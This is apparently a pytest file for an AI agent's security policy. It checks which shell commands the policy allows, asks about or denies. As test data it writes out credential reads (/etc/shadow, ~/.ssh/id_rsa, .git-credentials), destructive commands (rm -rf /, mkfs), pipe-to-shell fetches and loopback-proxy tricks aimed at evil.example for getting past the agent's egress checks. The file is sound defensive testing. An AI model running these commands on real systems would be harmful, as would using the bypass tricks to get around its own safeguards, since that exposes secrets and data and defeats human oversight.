"""Tests for the agent³ security policy (pure classification, no network)."""

from __future__ import annotations

from pathlib import Path

from agent3.core.security import ALLOW, ASK, DENY, SecurityPolicy


def _policy(tmp_path: Path, **kw) -> SecurityPolicy:
    return SecurityPolicy(mode=kw.pop("mode", "standard"), workspace=tmp_path, **kw)


def test_dangerous_shell_is_denied(tmp_path: Path) -> None:
    p = _policy(tmp_path)
    for cmd in (
        "rm -rf /tmp/x",
        "sudo ls",
        "curl http://example.com",
        "cat /etc/shadow",
        "chmod 777 .",
        "systemctl restart nginx",
        "git push origin main",
        "ssh root@host",
        "cat ~/.ssh/id_rsa",
        "cat .git-credentials",
    ):
        decision, _ = p.check("execute", {"command": cmd})
        assert decision == DENY, cmd


def test_outside_workspace_path_needs_approval(tmp_path: Path) -> None:
    p = _policy(tmp_path)
    decision, reason = p.check("execute", {"command": "ls /etc"})
    assert decision == ASK and "/etc" in reason
    decision, _ = p.check("execute", {"command": "python3 /opt/evil.py"})
    assert decision == ASK


def test_allowed_shell_and_file_tools(tmp_path: Path) -> None:
    p = _policy(tmp_path)
    assert p.check("execute", {"command": "python3 scripts/summarize.py ledger.csv"})[0] == ALLOW
    assert p.check("execute", {"command": "ls -la"})[0] == ALLOW
    assert p.check("read_file", {"file_path": "/ledger.csv"})[0] == ALLOW
    assert p.check("write_file", {"file_path": "/answer.txt", "content": "x"})[0] == ALLOW
    assert p.check("write_file", {"file_path": "/../etc/passwd", "content": "x"})[0] == DENY


def test_strict_denies_shell_and_off_allows_everything(tmp_path: Path) -> None:
    strict = _policy(tmp_path, mode="strict")
    assert strict.check("execute", {"command": "ls"})[0] == DENY
    off = _policy(tmp_path, mode="off")
    assert off.check("execute", {"command": "rm -rf /"})[0] == ALLOW


def test_approver_resolves_ask_and_records_events(tmp_path: Path) -> None:
    p = _policy(tmp_path, approver=lambda tool, args, reason: True)
    decision, reason = p.decide("execute", {"command": "pip install requests"})
    assert decision == ALLOW and "approved" in reason
    assert p.events and p.events[-1]["decision"] == ALLOW

    denied = _policy(tmp_path)
    assert denied.decide("execute", {"command": "pip install requests"})[0] == DENY
    assert denied.events[-1]["decision"] == DENY


def test_unknown_tool_is_allowed_by_default(tmp_path: Path) -> None:
    p = _policy(tmp_path)
    assert p.check("memory_recall", {"query": "x"})[0] == ALLOW


def test_extra_paths_allow_read_of_own_source() -> None:
    import tempfile

    from agent3.core.security import SecurityPolicy

    # NOTE: use /tmp explicitly — the harness kernel's TMPDIR lives under /root/.hermes (a denied path)
    base = Path(tempfile.mkdtemp(dir="/tmp"))
    repo = base / "repo"
    (repo / "src").mkdir(parents=True)
    (repo / "src" / "a.py").write_text("x = 1\n")
    p = SecurityPolicy(mode="standard", workspace=base / "ws", extra_paths=[repo])
    assert p.check("execute", {"command": f"cat {repo}/src/a.py"})[0] == "allow"
    assert p.check("execute", {"command": f"ls {repo} | head -5"})[0] == "allow"
    # other outside paths still need approval
    assert p.check("execute", {"command": "cat /etc/hosts"})[0] == "ask"
    assert p.check("execute", {"command": f"cat {repo}/../secret"})[0] == "ask"


def test_absolute_binary_inside_allowed_root() -> None:
    import tempfile

    from agent3.core.security import SecurityPolicy

    base = Path(tempfile.mkdtemp(dir="/tmp"))
    venv = base / "venv" / "bin"
    venv.mkdir(parents=True)
    (venv / "python").write_text("#!/bin/sh\n")
    p = SecurityPolicy(mode="standard", workspace=base / "ws", extra_paths=[base])
    assert p.check("execute", {"command": f"{venv}/python -m pytest"})[0] == "allow"
    # a binary with a non-allowlisted basename is still denied
    (venv / "evil").write_text("#!/bin/sh\n")
    assert p.check("execute", {"command": f"{venv}/evil"})[0] == "ask"
    # allowlisted basename outside our roots still needs approval
    assert p.check("execute", {"command": "/usr/bin/python3 -m pytest"})[0] == "ask"


def test_prose_is_not_flagged_as_scheduler_or_path(tmp_path) -> None:
    from agent3.core.security import SecurityPolicy

    p = SecurityPolicy(mode="standard", workspace=tmp_path)
    assert p.check("execute", {"command": 'echo "hello at world"'})[0] == "allow"
    assert p.check("execute", {"command": 'echo "a / b"'})[0] == "allow"
    assert p.check("execute", {"command": "at now + 5 minutes"})[0] == "deny"
    assert p.check("execute", {"command": "crontab -l"})[0] == "deny"


def test_system_mode_unrestricted_but_dangerous_asks(tmp_path) -> None:
    from agent3.core.security import SecurityPolicy

    p = SecurityPolicy(mode="system", workspace=tmp_path, extra_paths=[Path("/")])
    assert p.check("execute", {"command": "ls -la /root"})[0] == "allow"
    assert p.check("execute", {"command": "cat /etc/hostname"})[0] == "allow"
    assert p.check("execute", {"command": 'python3 -c "print(1)"'})[0] == "allow"
    assert p.check("execute", {"command": "apt-get install -y jq"})[0] == "ask"
    assert p.check("execute", {"command": "systemctl restart nginx"})[0] == "ask"
    assert p.check("execute", {"command": "chmod 600 /etc/x"})[0] == "ask"
    assert p.check("execute", {"command": "sudo id"})[0] == "ask"
    assert p.check("execute", {"command": "rm -rf /"})[0] == "deny"
    assert p.check("execute", {"command": "mkfs.ext4 /dev/sdb"})[0] == "deny"
    assert p.check("execute", {"command": "shutdown -h now"})[0] == "deny"
    # no path jail: outside-workspace paths are not asked in system mode
    assert p.check("execute", {"command": "ls /var/log/nginx"})[0] == "allow"


def test_system_mode_readonly_forms_skip_approval(tmp_path) -> None:
    """Read-only probes must not nag the user: systemctl queries, loopback HTTP, our own rm -r."""
    from agent3.core.security import SecurityPolicy

    p = SecurityPolicy(mode="system", workspace=tmp_path)
    # systemctl: read-only subcommands are allowed, mutating ones still ask
    for cmd in (
        "systemctl is-active agent3-gateway",
        "systemctl show -p ExecMainStartTimestamp,MainPID agent3-gateway",
        "systemctl status agent3-gateway --no-pager",
        "systemctl list-timers",
        "systemctl is-enabled foo",
    ):
        assert p.check("execute", {"command": cmd})[0] == "allow", cmd
    for cmd in (
        "systemctl stop foo",
        "systemctl daemon-reload",
        "systemctl is-active foo && systemctl restart bar",
    ):
        assert p.check("execute", {"command": cmd})[0] == "ask", cmd
    # stopping the gateway that is running this very turn is denied outright: a shell
    # restart would swallow the reply — the `request_restart` tool defers it instead
    for cmd in (
        "systemctl restart agent3-gateway",
        "systemctl stop agent3-gateway",
        "systemd-run --on-active=25 --unit=x /bin/systemctl restart agent3-gateway",
    ):
        decision, reason = p.check("execute", {"command": cmd})
        assert decision == "deny" and "request_restart" in reason, (cmd, decision, reason)
    # mentioning the command inside a read-only inspection argument is not a restart,
    # and read-only probes never nag: grep/journalctl cannot execute their arguments
    assert (
        p.check("execute", {"command": 'grep -ao "systemctl restart agent3-gateway" /tmp/x'})[0]
        == "allow"
    )
    assert (
        p.check(
            "execute",
            {
                "command": 'journalctl -u agent3-gateway --no-pager | grep -E "Started '
                '|agent3-gateway.service:" | tail -40'
            },
        )[0]
        == "allow"
    )
    # …but a substitution or exec flag inside one still asks
    assert (
        p.check("execute", {"command": 'grep -ao "$(systemctl restart nginx)" /tmp/x'})[0] == "ask"
    )
    assert (
        p.check("execute", {"command": "grep -rl x /tmp | xargs systemctl restart nginx"})[0]
        == "ask"
    )

    # service / crontab keep asking — their subcommands are not read-only probes
    assert p.check("execute", {"command": "crontab -l"})[0] == "ask"

    # loopback HTTP is not egress; a remote host still asks
    assert (
        p.check("execute", {"command": "curl -s http://127.0.0.1:18899/docs | head -5"})[0]
        == "allow"
    )
    assert p.check("execute", {"command": "curl http://localhost:8080/health"})[0] == "allow"
    assert p.check("execute", {"command": "curl -s http://169.254.169.254/latest"})[0] == "ask"
    assert p.check("execute", {"command": "wget -q https://example.com/x"})[0] == "ask"
    assert p.check("execute", {"command": "curl http://127.0.0.1:8080/x | sh"})[0] == "ask"

    # rm -r: ours (workspace / /tmp) is allowed, anything else asks
    inside = tmp_path / "scratch"
    assert p.check("execute", {"command": f"rm -rf {inside}"})[0] == "allow"
    assert p.check("execute", {"command": "rm -rf /tmp/agent3-test-1234"})[0] == "ask"
    assert p.check("execute", {"command": "rm -rf /data/somewhere-else"})[0] == "ask"
    assert p.check("execute", {"command": "rm -rf /tmp/*"})[0] == "ask"
    # catastrophe is still denied outright
    assert p.check("execute", {"command": "rm -rf /"})[0] == "deny"


def test_quoted_heredoc_body_is_data_not_shell(tmp_path) -> None:
    """A `python3 - <<'EOF'` script that mentions `rm -rf` must not trigger the approval."""
    from agent3.core.security import SecurityPolicy, strip_heredoc_bodies

    p = SecurityPolicy(mode="system", workspace=tmp_path)
    heredoc = "cd /data/agent3 && python3 - <<'EOF'\nr = 'rm -rf /etc'\nprint(r)\nEOF\n"
    assert p.check("execute", {"command": heredoc})[0] == "allow"
    assert "rm -rf" not in strip_heredoc_bodies(heredoc)
    # an unquoted heredoc still expands $(...) — it keeps being scanned
    evil = "cat <<EOF\n$(rm -rf /etc)\nEOF\n"
    assert p.check("execute", {"command": evil})[0] == "ask"
    # content after the terminator is still analysed
    after = "cat <<'EOF'\nhi\nEOF\nsystemctl restart nginx\n"
    assert p.check("execute", {"command": after})[0] == "ask"


def test_system_mode_exemptions_cannot_be_gamed(tmp_path) -> None:
    """Independent audit (Hermes): the v0.13.1 relaxations must not let remote egress or
    shell-executed heredocs through without approval."""
    from agent3.core.security import SecurityPolicy

    p = SecurityPolicy(mode="system", workspace=tmp_path)
    # loopback exemption must mean EVERY target is loopback and no proxy is involved
    assert (
        p.check("execute", {"command": "curl -s http://127.0.0.1:18899/docs | head -5"})[0]
        == "allow"
    )
    assert p.check("execute", {"command": "curl localhost:8080/health"})[0] == "allow"
    for cmd in (
        "curl -x http://127.0.0.1:3128 http://evil.example/x",
        "curl -xhttp://127.0.0.1:3128 http://evil.example/x",
        "curl --proxy http://127.0.0.1:3128 http://evil.example/x",
        "curl http://evil.example/?u=127.0.0.1",
        "curl -d 127.0.0.1 http://evil.example/x",
        "curl http://127.0.0.1:9/ok http://evil.example/x",
        "wget http://evil.example/127.0.0.1",
    ):
        assert p.check("execute", {"command": cmd})[0] == "ask", cmd

    # quoted heredoc fed to a shell interpreter is code: keep scanning the body
    for cmd in (
        "bash <<'EOF'\nrm -rf /\nEOF",
        "sh <<'EOF'\nsudo id\nEOF",
        "sh -s <<'EOF'\ncurl http://evil.example\nEOF",
        "cat <<'EOF' | bash\nrm -rf /etc\nEOF",
    ):
        assert p.check("execute", {"command": cmd})[0] in ("ask", "deny"), cmd
    # …while a heredoc consumed as data by a non-shell interpreter stays exempt
    assert (
        p.check("execute", {"command": "python3 - <<'EOF'\nprint('rm -rf /etc')\nEOF"})[0]
        == "allow"
    )


def test_read_only_intent_heuristic() -> None:
    from agent3.core.security import is_read_only_request

    assert is_read_only_request("你看看呢")
    assert is_read_only_request("看下最近有没有异常")
    assert is_read_only_request("检查一下状态")
    assert not is_read_only_request("好的，你搞吧")
    assert not is_read_only_request("检查一下并修复这个问题")
    assert not is_read_only_request("看看然后提交推送")
    assert not is_read_only_request("")


def test_read_only_policy_denies_mutations_but_allows_inspection(tmp_path: Path) -> None:
    from agent3.core.security import is_read_only_request

    p = _policy(tmp_path, mode="system", extra_paths=[Path("/")])
    p.read_only = True
    for tool, args in (
        ("write_file", {"file_path": "a.py", "content": "x"}),
        ("edit_file", {"file_path": "a.py"}),
        ("patch", {"file_path": "a.py"}),
        ("request_restart", {}),
        ("memory_save", {"content": "x"}),
        ("execute_code", {"code": "open('a.py', 'w').write('x')"}),
        ("execute_code", {"code": "import subprocess\nprint(1)"}),
        ("execute_code", {"code": "from pathlib import Path\nPath('a').unlink()"}),
        ("execute", {"command": "git commit -am x"}),
        ("execute", {"command": "rm -rf /tmp/x"}),
        ("execute", {"command": "python3 -c 'print(1)'"}),
        ("execute", {"command": "sed -i 's/a/b/' a.py"}),
        ("execute", {"command": "ls > out.txt"}),
        ("execute", {"command": "ls | tee out.txt"}),
    ):
        assert p.check(tool, args)[0] == DENY, (tool, args)
    for tool, args in (
        ("read_file", {"file_path": "a.py"}),
        ("ls", {"path": "."}),
        ("grep", {"pattern": "x", "path": "."}),
        ("execute", {"command": "git status"}),
        ("execute", {"command": "git -C /data/agent3 log --oneline -5"}),
        ("execute", {"command": "ls -la && cat a.py"}),
        ("execute", {"command": "sed -n '1,20p' a.py"}),
        ("execute", {"command": "ls | wc -l"}),
        # read-only probes that used to be blocked by the tiny allowlist
        ("execute", {"command": "ps -eo pid,lstart,args"}),
        ("execute", {"command": "journalctl -u agent3-gateway -n 30 --no-pager"}),
        ("execute", {"command": "systemctl show agent3-gateway -p MainPID"}),
        ("execute", {"command": "/data/envs/agent3/bin/agent3 --version"}),
        ("execute", {"command": "agent3 doctor"}),
        ("execute_code", {"code": "print(1)"}),
        ("execute_code", {"code": "print(read_file(file_path='a.py'))"}),
    ):
        assert p.check(tool, args)[0] == ALLOW, (tool, args)
    assert is_read_only_request("看看") is True


def test_foreground_sleep_is_blocked_but_background_sleep_is_allowed(tmp_path) -> None:
    p = _policy(tmp_path, mode="system")
    decision, why = p.check("execute", {"command": "sleep 90 && echo done"})
    assert decision == DENY
    assert "sleep" in why
    # short sleeps and background processes are not foreground blocking waits
    assert p.check("execute", {"command": "sleep 5"})[0] == ALLOW
    assert p.check("process_start", {"command": "sleep 90"})[0] == ALLOW


def test_readonly_inspection_arguments_are_not_high_risk() -> None:
    """Words like `systemctl restart` inside grep/journalctl arguments are data."""
    from agent3.core.security import TIER_HIGH, TIER_LOCAL, action_tier, split_segments

    assert split_segments('grep -E "a | b" f && tail -3') == ['grep -E "a | b" f', "tail -3"]
    assert split_segments("a ; b || c") == ["a", "b", "c"]

    for tool, args in (
        ("execute", {"command": 'grep -ao "systemctl restart agent3-gateway" /tmp/x'}),
        (
            "execute",
            {
                "command": 'journalctl -u agent3-gateway --no-pager | grep -E "agent3-gateway.service:"'
            },
        ),
        (
            "execute_code",
            {
                "code": "import subprocess\nsubprocess.run(\"grep -rl 'systemctl restart' /var/log\", shell=True)"
            },
        ),
        (
            "execute_code",
            {
                "code": 'import subprocess\nsubprocess.run("journalctl -u agent3-gateway | tail -5", shell=True)'
            },
        ),
    ):
        assert action_tier(tool, args)[0] == TIER_LOCAL, (tool, args)

    # real actions inside code still escalate per action
    for tool, args in (
        ("execute_code", {"code": 'import os; os.system("systemctl restart nginx")'}),
        (
            "execute_code",
            {"code": 'import subprocess\nsubprocess.run("git commit -m x", shell=True)'},
        ),
        (
            "execute_code",
            {"code": 'subprocess.run("echo hi > /data/agent3/agent3-gateway.env", shell=True)'},
        ),
        (
            "execute_code",
            {"code": 'subprocess.run("grep x f | xargs systemctl restart nginx", shell=True)'},
        ),
    ):
        assert action_tier(tool, args)[0] == TIER_HIGH, (tool, args)


def test_execution_tier_high_risk_gate(tmp_path: Path) -> None:
    from agent3.core.security import (
        TIER_HIGH,
        TIER_LOCAL,
        TIER_SAFE,
        SecurityPolicy,
        action_tier,
    )

    assert action_tier("read_file", {"file_path": "a.py"})[0] == TIER_SAFE
    assert action_tier("write_file", {"file_path": "a.py"})[0] == TIER_LOCAL
    assert action_tier("execute", {"command": "git status"})[0] == TIER_LOCAL
    assert action_tier("execute", {"command": "pip install jq"})[0] == TIER_LOCAL

    high_cases = (
        ("execute", {"command": "cd /data/agent3 && git commit -am x"}),
        ("execute", {"command": "git -C /data/agent3 push origin HEAD"}),
        ("execute", {"command": "systemctl restart nginx"}),
        ("execute", {"command": "crontab -e"}),
        ("process_start", {"command": "git commit -am x"}),
        ("execute_code", {"code": "import os; os.system('git push origin main')"}),
        ("write_file", {"file_path": "/data/agent3/agent3-gateway.env", "content": "X=1"}),
        ("edit_file", {"file_path": "/root/.hermes/config.yaml"}),
        ("cron_add", {"schedule": "every 1h", "prompt": "x"}),
        ("cron_remove", {"job_id": "x"}),
        ("delegate_task", {"goal": "x"}),
        ("request_restart", {}),
        ("computer_use", {"action": "click"}),
        ("claude_code", {"prompt": "x"}),
    )
    for tool, args in high_cases:
        tier, why = action_tier(tool, args)
        assert tier == TIER_HIGH and why, (tool, args, tier, why)

    for cmd in (
        "echo X=1 >> /data/agent3/agent3-gateway.env",
        "sed -i 's/a/b/' /root/.hermes/config.yaml",
        "cp /tmp/x ~/.ssh/authorized_keys",
    ):
        assert action_tier("execute", {"command": cmd})[0] == TIER_HIGH, cmd

    p = SecurityPolicy(mode="system", workspace=tmp_path)
    for tool, args in high_cases:
        decision, reason = p.check(tool, args)
        assert decision == ASK and "high-risk" in reason, (tool, args, decision, reason)
    # harmless local-tier shell operations stay on their old decisions
    assert p.check("execute", {"command": "git status"})[0] == ALLOW
    assert p.check("execute", {"command": "pip install jq"})[0] == ASK


def test_execute_code_parameter_hint(tmp_path: Path) -> None:
    p = _policy(tmp_path, mode="system")
    decision, reason = p.check("execute", {"code": "print(1)"})
    assert decision == DENY
    assert "execute_code" in reason and "command" in reason
